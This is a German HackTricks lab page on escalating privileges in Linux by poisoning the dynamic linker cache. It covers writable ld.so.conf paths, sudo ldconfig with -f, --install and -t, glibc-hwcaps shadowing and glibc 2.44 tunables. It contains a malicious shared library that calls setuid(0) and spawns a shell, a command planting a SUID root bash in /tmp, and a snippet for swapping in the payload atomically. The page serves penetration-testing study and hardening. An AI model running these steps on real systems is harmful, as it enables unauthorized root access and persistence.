# <span class="translation-source-anchor" id="ldso-privesc-exploit-example"></span>Beispiel für einen ld.so-Privesc-Exploit

{{#include ../../banners/hacktricks-training.md}}

Diese Seite ist ein fokussiertes Labor zum Vergiften des **System-Linker-Caches über `/etc/ld.so.conf` oder `ldconfig`**. Informationen zu fehlenden Bibliotheksinjektionen, beschreibbarem `RPATH`/`RUNPATH`, `LD_PRELOAD` und anderem allgemeinen Missbrauch des SUID-Linkers findest du unter [Missbrauch von SUID-Shared-Libraries und Linkern](suid-shared-library-and-linker-abuse.md).

## <span class="translation-source-anchor" id="prepare-the-environment"></span>Die Umgebung vorbereiten

Im folgenden Abschnitt findest du den Code der Dateien, mit denen wir die Umgebung vorbereiten werden.

{{#tabs}}
{{#tab name="sharedvuln.c"}}

```c
#include <stdio.h>
#include "libcustom.h"

int main(){
    printf("Welcome to my amazing application!\n");
    vuln_func();
    return 0;
}
```

{{#endtab}}

{{#tab name="libcustom.h"}}

```c
#include <stdio.h>

void vuln_func();
```

{{#endtab}}

{{#tab name="libcustom.c"}}

```c
#include <stdio.h>

void vuln_func()
{
    puts("Hi");
}
```

{{#endtab}}
{{#endtabs}}

1. **Erstelle** diese Dateien auf deinem Rechner im selben Ordner.
2. **Kompiliere** die **Bibliothek**: `gcc -shared -o libcustom.so -fPIC libcustom.c`
3. **Kopiere** `libcustom.so` nach `/usr/lib` und aktualisiere den Cache: `sudo cp libcustom.so /usr/lib && sudo ldconfig` (Root-Rechte)
4. **Kompiliere** die **ausführbare Datei**: `gcc sharedvuln.c -o sharedvuln -lcustom`

### <span class="translation-source-anchor" id="check-the-environment"></span>Umgebung überprüfen

Prüfe, ob _libcustom.so_ aus _/usr/lib_ **geladen** wird und ob du die Binärdatei **ausführen** kannst.

```
$ ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007ffc9a1f7000)
	libcustom.so => /usr/lib/libcustom.so (0x00007fb27ff4d000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fb27fb83000)
	/lib64/ld-linux-x86-64.so.2 (0x00007fb28014f000)

$ ./sharedvuln
Welcome to my amazing application!
Hi
```

### <span class="translation-source-anchor" id="useful-triage-commands"></span>Nützliche Befehle für die Triage

Wenn du ein echtes Ziel angreifst, überprüfe den **genauen Bibliotheksnamen** , den die Binärdatei benötigt, was der Loader **derzeit auflöst** und welche konfigurierten Pfade beschreibbar sind, ohne den aktiven Cache zu verändern.<sup>[[1]](#references)[[2]](#references)[[5]](#references)</sup>

```bash
# Needed SONAME and program interpreter
readelf -d ./sharedvuln | grep NEEDED
interp=$(readelf -l ./sharedvuln | sed -n 's/.*interpreter: \(.*\)]/\1/p')

# Cached candidates and the path selected by the loader
ldconfig -p | grep -F libcustom
"$interp" --list ./sharedvuln 2>/dev/null
"$interp" --inhibit-cache --list ./sharedvuln 2>/dev/null
LD_DEBUG=libs ./sharedvuln 2>&1 | grep -E 'find library|trying file'

# Configuration, writable config objects, and every component of a configured path
grep -RnsEv '^[[:space:]]*(#|$)' /etc/ld.so.conf /etc/ld.so.conf.d 2>/dev/null
find /etc/ld.so.conf /etc/ld.so.conf.d -writable -ls 2>/dev/null
namei -l /home/ubuntu/lib

# Enumerate what ldconfig would scan without changing links (-X) or the cache (-N)
/sbin/ldconfig -N -X -v 2>/dev/null
```

Verwende `ldd` nur für eine **vertrauenswürdige** ausführbare Datei. Manche Implementierungen oder ungewöhnlichen ELF-Interpreter können dazu führen, dass von Angreifern kontrollierter Code ausgeführt wird; `objdump -p ./file | grep NEEDED` listet direkte Abhängigkeiten sicher auf. Bei einem vertrauenswürdigen Ziel zeigt der Aufruf des ermittelten Interpreters mit `--list` die tatsächliche Auflösung. Vergleiche diese Ausgabe mit `--inhibit-cache --list`: Eine Abweichung beweist, dass `/etc/ld.so.cache` und nicht eine gewöhnliche Suchpfadregel das Objekt ausgewählt hat.<sup>[[1]](#references)[[4]](#references)</sup>

Ein paar nützliche Fallstricke:

- `sudo echo ... > /etc/ld.so.conf.d/x.conf` funktioniert normalerweise **nicht** , weil
  die Umleitung von deiner aktuellen Shell ausgeführt wird. Verwende stattdessen
  `echo "/home/ubuntu/lib" | sudo tee /etc/ld.so.conf.d/privesc.conf`.
- **SUID-/privilegierte** Binärdateien laufen im **sicheren Ausführungsmodus**: `LD_LIBRARY_PATH`
  wird ignoriert, während `LD_PRELOAD` eingeschränkt ist (Namen mit Schrägstrich werden
  ignoriert, und nur Bibliotheken in Standardverzeichnissen, die als setuid markiert sind, können
  vorab geladen werden). Sobald root `ldconfig` ausführt, können Verzeichnisse in
  `/etc/ld.so.conf` in `/etc/ld.so.cache` aufgenommen werden. Diese Fehlkonfiguration kann
  also weiterhin privilegierte Programme betreffen.<sup>[[1]](#references)[[2]](#references)</sup>
- `LD_DEBUG` wird im sicheren Ausführungsmodus ebenfalls ignoriert, sofern `/etc/suid-debug` nicht existiert. Erstelle die Ablaufverfolgung daher bei einem gleichwertigen Lauf ohne SUID, statt eine Ausgabe bei der privilegierten Ausführung zu erwarten.<sup>[[1]](#references)</sup>
- Ab glibc 2.33 stellt der dynamische Loader außerdem
  `--list-diagnostics` bereit. Die Option gibt maschinenlesbare Loader-Diagnosen und
  Informationen zu integrierten Suchpfaden aus, wenn ein Hijack nicht wie erwartet funktioniert.<sup>[[1]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="cache-and-soname-constraints"></span>Einschränkungen bei Cache und SONAME

`ldconfig` nimmt nicht jede beliebige Datei in einem konfigurierten Verzeichnis in den Cache auf: Es untersucht ELF-Header, erkennt Namen, die `lib*.so*` oder `ld-*.so*` entsprechen, und erwartet die übliche `libfoo.so -> libfoo.so.1 -> libfoo.so.1.12`-Kette. Das eingeschleuste Objekt muss daher die Zielarchitektur bzw. -klasse, den exakten `DT_NEEDED`-Namen (normalerweise sein `DT_SONAME`) sowie alle Symbole und Versionen aufweisen, die das betroffene Programm auflöst.<sup>[[2]](#references)</sup>

```bash
readelf -h /home/ubuntu/lib/libcustom.so | grep -E 'Class:|Machine:'
readelf -d /home/ubuntu/lib/libcustom.so | grep SONAME
readelf -Ws /home/ubuntu/lib/libcustom.so | grep vuln_func
ldconfig -p | grep -F 'libcustom.so'
```

Bevorzugen Sie eine zielprogrammspezifische Bibliothek wie in diesem Beispiel. Das Überschreiben eines verbreiteten SONAME mit einem unvollständigen Objekt kann jeden Prozess beeinträchtigen, der es auflöst, bevor das vorgesehene privilegierte Zielprogramm ausgeführt wird.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="cached-path-persistence-and-atomic-swaps"></span>Persistenz über zwischengespeicherte Pfade und atomare Austauschvorgänge

Der Cache speichert eine Zuordnung von **Bibliotheksnamen zu Pfaden** ; das Shared Object selbst ist darin nicht enthalten. Sobald ein vom Angreifer kontrollierter Pfad im Cache gespeichert ist, wirkt sich das Ersetzen des Objekts genau an diesem Pfad auf neu gestartete Prozesse aus, ohne dass `ldconfig` erneut ausgeführt werden muss. So lässt sich ein nützliches Time-of-Check-to-Time-of-Use-Muster umsetzen: Während ein Administrator den Cache neu erstellt oder überprüft, wird eine gültige Bibliothek bereitgestellt; anschließend wird die Payload atomar an ihre Stelle verschoben. Bereits laufende Prozesse behalten das bereits eingebundene Objekt.<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

```bash
cache_path=$("$interp" --list ./sharedvuln | awk '/libcustom\.so/{print $3; exit}')
cp ./payload.so "${cache_path}.new"
mv -f "${cache_path}.new" "$cache_path"
```

Ebenso wird ein bereits geschriebener Eintrag nicht automatisch entfernt, wenn die bösartige Zeile aus `ld.so.conf` gelöscht wird: Der Administrator muss das nicht vertrauenswürdige Objekt entfernen, Eigentümer und Schreibrechte korrigieren und den Cache neu erstellen. Verwenden Sie zum Unterscheiden eines veralteten Cache-Eintrags von einem weiterhin aktiven Konfigurationspfad den obigen Vergleich mit `--inhibit-cache`.<sup>[[1]](#references)[[2]](#references)</sup>

## Exploit

Nehmen wir in diesem Szenario an, ein Administrator hat einen anfälligen Eintrag in eine
Datei unter `/etc/ld.so.conf.d/` aufgenommen, die von der Systemdatei
`/etc/ld.so.conf` eingebunden wird.<sup>[[1]](#references)[[2]](#references)</sup>

```bash
echo "/home/ubuntu/lib" | sudo tee /etc/ld.so.conf.d/privesc.conf
```

Der anfällige Ordner ist _/home/ubuntu/lib_ (auf den wir Schreibzugriff haben).\
**Herunterladen und kompilieren** Sie den folgenden Code in diesem Pfad:

```c
// gcc -shared -fPIC -Wl,-soname,libcustom.so -o libcustom.so libcustom.c

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/types.h>

void vuln_func(void){
    setgid(0);
    setuid(0);
    puts("I'm the bad library");
    system("/bin/sh");
}
```

Wenn Sie davon ausgehen, dass später **root** (oder ein anderes privilegiertes Konto) die anfällige Binärdatei ausführt, ist es normalerweise besser, ein **Artefakt im Besitz von root** zu hinterlassen, statt eine interaktive Shell zu starten. Zum Beispiel:

```c
system("cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash");
```

Nach der privilegierten Ausführung können Sie dann `/tmp/rootbash -p` verwenden.

Nachdem wir nun die **bösartige Bibliothek libcustom im fehlerhaft konfigurierten** Pfad erstellt haben, muss der Standardcache durch eine erfolgreiche privilegierte Ausführung von **`ldconfig`** neu erstellt werden. Ein Neustart hilft nur, wenn der lokale Startvorgang den betreffenden Befehl tatsächlich aufruft; andernfalls müssen Sie auf eine Aktion des Administrators warten oder, falls verfügbar, eine unsichere sudo-Regel verwenden.<sup>[[2]](#references)</sup>

Sobald dies geschehen ist, **prüfen Sie erneut** , von wo die ausführbare Datei `sharedvuln` die Bibliothek `libcustom.so` lädt:

```c
$ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007ffeee766000)
	libcustom.so => /home/ubuntu/lib/libcustom.so (0x00007f3f27c1a000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007f3f27850000)
	/lib64/ld-linux-x86-64.so.2 (0x00007f3f27e1c000)
```

Wie Sie sehen, **wird sie aus `/home/ubuntu/lib` geladen** . Führt ein beliebiger Benutzer die Datei aus, wird eine Shell gestartet:

```c
$ ./sharedvuln
Welcome to my amazing application!
I'm the bad library
$ whoami
ubuntu
```

> [!TIP]
> Beachten Sie, dass wir in diesem Beispiel keine Rechte ausgeweitet haben. Wenn wir jedoch die ausgeführten Befehle ändern und **darauf warten, dass root oder ein anderer privilegierter Benutzer die anfällige Binärdatei ausführt** , können wir unsere Rechte ausweiten.

### <span class="translation-source-anchor" id="modern-glibc-hwcaps-shadowing"></span>Shadowing mit modernem `glibc-hwcaps`

Seit glibc 2.33 kann der Loader optimierte Bibliotheken in `glibc-hwcaps/<level>/` innerhalb **jedes Bibliothekssuchverzeichnisses** bevorzugen. Daher reicht es nicht aus, nur `/home/ubuntu/lib` zu überprüfen: Ein beschreibbares, kompatibles Unterverzeichnis wie `/home/ubuntu/lib/glibc-hwcaps/x86-64-v3/` kann die Basisbibliothek überschreiben, nachdem `ldconfig` sie indexiert hat, während andere CPUs weiterhin das Basisobjekt verwenden. Dies ermöglicht außerdem eine architekturspezifische Übernahme, die bei einer Validierung auf einer anderen CPU unentdeckt bleiben kann.<sup>[[1]](#references)[[3]](#references)</sup>

```bash
# The loader prints the supported levels in priority order
"$interp" --help | sed -n '/Subdirectories of glibc-hwcaps/,$p'
find /home/ubuntu/lib/glibc-hwcaps -type d -writable -ls 2>/dev/null

# Example for a host that reports x86-64-v3 as supported
mkdir -p /home/ubuntu/lib/glibc-hwcaps/x86-64-v3
gcc -shared -fPIC -Wl,-soname,libcustom.so \
  -o /home/ubuntu/lib/glibc-hwcaps/x86-64-v3/libcustom.so libcustom.c
sudo ldconfig
ldconfig -p | grep -F libcustom.so
"$interp" --list ./sharedvuln | grep -F libcustom.so
```

Die aktuellen Empfehlungen zur Härtung von glibc raten davon ab, doppelte SONAMEs, nicht standardmäßige Suchpfade und Objekte in `glibc-hwcaps`-Unterverzeichnissen zu verwenden. Bei einer Prüfung sollten Eigentümer- und Schreibrechte rekursiv für konfigurierte Verzeichnisse und alle Komponenten ihrer übergeordneten Pfade kontrolliert werden.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="other-misconfigurations---same-vuln"></span>Andere Fehlkonfigurationen – dieselbe Schwachstelle

Im vorherigen Beispiel haben wir eine Fehlkonfiguration simuliert, bei der ein Administrator **einen nicht privilegierten Ordner in einer Konfigurationsdatei unter `/etc/ld.so.conf.d/` festgelegt hat**.\
Es gibt jedoch weitere Fehlkonfigurationen, die dieselbe Schwachstelle verursachen können: Wenn Sie **Schreibberechtigungen** für eine geladene **Konfigurationsdatei** haben, eine Datei in einem beschreibbaren Verzeichnis `/etc/ld.so.conf.d/` erstellen können, oder Schreibzugriff auf `/etc/ld.so.conf` haben, können Sie dieselbe Schwachstelle konfigurieren und ausnutzen.<sup>[[1]](#references)[[2]](#references)</sup>

## Exploit 2

**Angenommen, Sie haben sudo-Berechtigungen für `ldconfig`**. `ldconfig` akzeptiert Verzeichnisse zum Durchsuchen als Positionsargumente. Die kürzeste Form zur Manipulation des Caches ist daher oft einfach:<sup>[[2]](#references)</sup>

```bash
sudo ldconfig /tmp
```

Alternativ wählt `-f` eine andere Konfigurationsdatei aus, während die Ausgabe weiterhin im Standard-Cache landet. Das ist nützlich, wenn ein Argumentfilter Positionsverzeichnisse blockiert, aber `-f` zulässt, oder wenn mehrere Pfade eingeschleust werden müssen:<sup>[[2]](#references)</sup>

```bash
cd /tmp
mkdir -p conf
echo "include /tmp/conf/*" > fake.ld.so.conf
echo "/tmp" > conf/evil.conf
```

Erstellen Sie nun, wie im **vorherigen Exploit** beschrieben, **die schädliche Bibliothek unter `/tmp`**.\
Laden wir schließlich den Pfad und prüfen, von wo die Binärdatei die Bibliothek lädt:

```bash
# -f changes the input configuration; the default output is still /etc/ld.so.cache
sudo ldconfig -f fake.ld.so.conf

ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007fffa2dde000)
	libcustom.so => /tmp/libcustom.so (0x00007fcb07756000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fcb0738c000)
	/lib64/ld-linux-x86-64.so.2 (0x00007fcb07958000)
```

**Wie Sie sehen, können Sie dieselbe Schwachstelle ausnutzen, wenn Sie sudo-Berechtigungen für `ldconfig` haben.** Bei der Bewertung einer eingeschränkten sudo-Regel sind die Details der Optionen wichtig: `-f` wählt eine andere Konfiguration aus, erstellt aber weiterhin `/etc/ld.so.cache` neu; `-C` leitet den Cache an einen anderen Ort um; `-N` verhindert die Neuerstellung des Caches; und `-X` verhindert die Aktualisierung von Links, erstellt den Cache aber **weiterhin neu, sofern die Option nicht mit `-N` kombiniert wird**. `-n` impliziert `-N`: Damit können Links in angegebenen Verzeichnissen aktualisiert, aber keine Cache-Einträge eingeschleust werden; `-r` arbeitet unterhalb eines alternativen Wurzelverzeichnisses und ändert normalerweise nicht den Cache des Hosts.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="glibc-244-installing-a-prebuilt-cache"></span>glibc 2.44: Installation eines vorgefertigten Caches

glibc 2.44 hat `ldconfig --install SOURCE` hinzugefügt. Damit wird ein vorgefertigter Cache atomar an das ausgewählte Cache-Ziel kopiert (standardmäßig `/etc/ld.so.cache` des Hosts, sofern dies nicht durch `-C` oder `-r` geändert wird). Das ist ein weiteres gefährliches Argument für sudoers-Regeln und privilegierte Wrapper: Ein Angreifer kann **ohne besondere Berechtigungen** einen gültigen Cache erstellen und anschließend mit dem erlaubten Aufruf von `--install` den System-Cache ersetzen. Der Installationspfad prüft die Cache-Magie, generiert seine Einträge aber nicht anhand einer vertrauenswürdigen Konfiguration neu.<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Build a valid cache as the unprivileged user. -X avoids changing symlinks.
/sbin/ldconfig -X -f /dev/null -t /dev/null \
  -C /tmp/evil.ld.so.cache /tmp
/sbin/ldconfig -p -C /tmp/evil.ld.so.cache | grep -F libcustom.so

# Dangerous when sudo permits ldconfig with attacker-selected arguments.
sudo /sbin/ldconfig --install /tmp/evil.ld.so.cache
"$interp" --list ./sharedvuln | grep -F libcustom.so
```

Der Cache enthält weiterhin **Pfadnamen** statt Bibliotheksdaten. Daher muss `/tmp/libcustom.so` beim Start des Zielprozesses noch vorhanden und kompatibel sein. Filter, die lediglich `-f`, Positionsverzeichnisse oder `-t` zurückweisen, sind unter glibc 2.44 daher unvollständig: Weisen Sie auch `--install`/`-I` zurück oder delegieren Sie vorzugsweise überhaupt nicht `ldconfig`.<sup>[[9]](#references)[[10]](#references)</sup>

## <span class="translation-source-anchor" id="glibc-244-cached-system-wide-tunables"></span>glibc 2.44: systemweit zwischengespeicherte Tunables

Ab glibc 2.44 verarbeitet `ldconfig` auch `/etc/tunables.conf` und speichert die Einstellungen als Erweiterung in `/etc/ld.so.cache`. Die Datei akzeptiert `include`-Direktiven und Filter pro Prozess. Präfixe steuern den Geltungsbereich: `@`/`onlysecure` gilt nur für `AT_SECURE`-Prozesse, `$`/`nonsecure` schließt sie aus, und `*`/`anysecure` gilt für beide. **Ein Eintrag ohne Präfix gilt standardmäßig für nicht sichere Prozesse**, sodass ein Angreifer explizit `@` oder `*` verwenden muss, um Programme mit setuid-, setgid- oder durch Capabilities erweiterten Rechten zu beeinflussen. Dadurch erweitert sich der Prüfbereich über Bibliotheksverzeichnisse hinaus: Eine beschreibbare Tunables-Konfiguration oder eine darin eingebundene Datei kann künftige Programmstarts beeinflussen, nachdem der privilegierte Cache neu erstellt wurde.<sup>[[7]](#references)[[9]](#references)</sup>

Dieselbe Version ergänzt `ldconfig -t TUNCONF`. Damit wird eine alternative Tunables-Datei ausgewählt, während weiterhin der normale Cache geschrieben wird, sofern keine andere Option dies ändert. Daher müssen Wrapper und sudo-Regeln, die nur `-f` blockieren sollten, auch `-t`, beliebige Positionsverzeichnisse, `--install` und Manipulationen der Cache-Ausgabe ablehnen.<sup>[[7]](#references)[[8]](#references)[[10]](#references)</sup>

```bash
# Detection / lab-only proof of cache influence
find /etc/tunables.conf -writable -ls 2>/dev/null
grep -nE '^[[:space:]]*include' /etc/tunables.conf 2>/dev/null
ldconfig --help | grep -E 'TUNCONF|tunables'
printf '*glibc.malloc.check=3\n' > /tmp/evil.tunconf
sudo ldconfig -t /tmp/evil.tunconf
"$interp" --list-tunables | grep -F glibc.malloc.check
sudo ldconfig                         # rebuild from the real configuration
```

### <span class="translation-source-anchor" id="target-selective-tunables"></span>Zielselektive Tunables

Der Filter `[proc:PATTERN]` wendet die folgenden Einträge nur an, wenn der vollständige `/proc/self/exe`-Pfad der ausführbaren Datei (falls `PATTERN` mit `/` beginnt) oder ihr Basisname übereinstimmt. Ein Filter endet beim nächsten Filter, bei `[]`, am Dateiende oder an einer Include-Dateigrenze. Dadurch fällt ein vergifteter Cache weniger auf, da sich das veränderte Verhalten auf ein einziges privilegiertes Ziel beschränken lässt.<sup>[[7]](#references)</sup>

```ini
# Affect only this AT_SECURE executable; "-" also forbids env overrides.
[proc:/usr/bin/passwd]
-@glibc.malloc.check=3
[]
```

Das Präfix `-`/`nonoverridable` verhindert, dass `GLIBC_TUNABLES` einen zwischengespeicherten Wert überschreibt; `+`/`overridable` stellt das normale Überschreibungsverhalten wieder her. Bei `AT_SECURE`-Prozessen wird die Umgebungsvariable ohnehin vollständig ignoriert. Behandeln Sie das Dateiformat als versionsabhängig – das glibc-Projekt garantiert keine stabile Schnittstelle – und ermitteln Sie die unterstützten Namen und Werte mit `"$interp" --list-tunables`, bevor Sie eine gezielte Wirkung anstreben.<sup>[[7]](#references)[[9]](#references)</sup>

Dies führt nicht automatisch zur Ausführung beliebigen Codes. Es handelt sich um eine privilegierte Primitive zur **Manipulation des Loader-Verhaltens** : glibc warnt ausdrücklich, dass systemweite Werte sicherheitsrelevante Tunables auf setuid-/setgid-Programme anwenden können, ohne sie für jedes Tunable einzeln sicherheitsseitig zu prüfen. Achten Sie auf zielspezifische Änderungen am Allokator, Änderungen an der CPU-Härtung oder Denial-of-Service-Bedingungen, statt von einer universell einsetzbaren Nutzlast auszugehen.<sup>[[7]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [ld.so(8) – Linux-Handbuchseite](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [2] [ldconfig(8) – Linux-Handbuchseite](https://man7.org/linux/man-pages/man8/ldconfig.8.html)
- [3] [Härtung des dynamischen Linkers – Die GNU C Library](https://sourceware.org/glibc/manual/latest/html_node/Dynamic-Linker-Hardening.html)
- [4] [ldd(1) – Linux-Handbuchseite](https://man7.org/linux/man-pages/man1/ldd.1.html)
- [5] [readelf (GNU-Binutils)](https://www.sourceware.org/binutils/docs/binutils/readelf.html)
- [6] [Diagnose des dynamischen Linkers (Die GNU C Library)](https://sourceware.org/glibc/manual/latest/html_node/Dynamic-Linker-Diagnostics.html)
- [7] [Systemweite Tunables (Die GNU C Library 2.44)](https://sourceware.org/glibc/manual/2.44/html_node/System_002dwide-Tunables.html)
- [8] [Systemweite Tunables hinzufügen: ldconfig-Teil (Patch v6 1/4)](https://sourceware.org/pipermail/libc-alpha/2026-March/175984.html)
- [9] [Die GNU C Library Version 2.44 ist jetzt verfügbar](https://sourceware.org/pipermail/libc-alpha/2026-July/179159.html)
- [10] [glibc-2.44-ldconfig-Quellcode](https://sourceware.org/git/?p=glibc.git;a=blob;f=elf/ldconfig.c;hb=glibc-2.44)
{{#include ../../banners/hacktricks-training.md}}
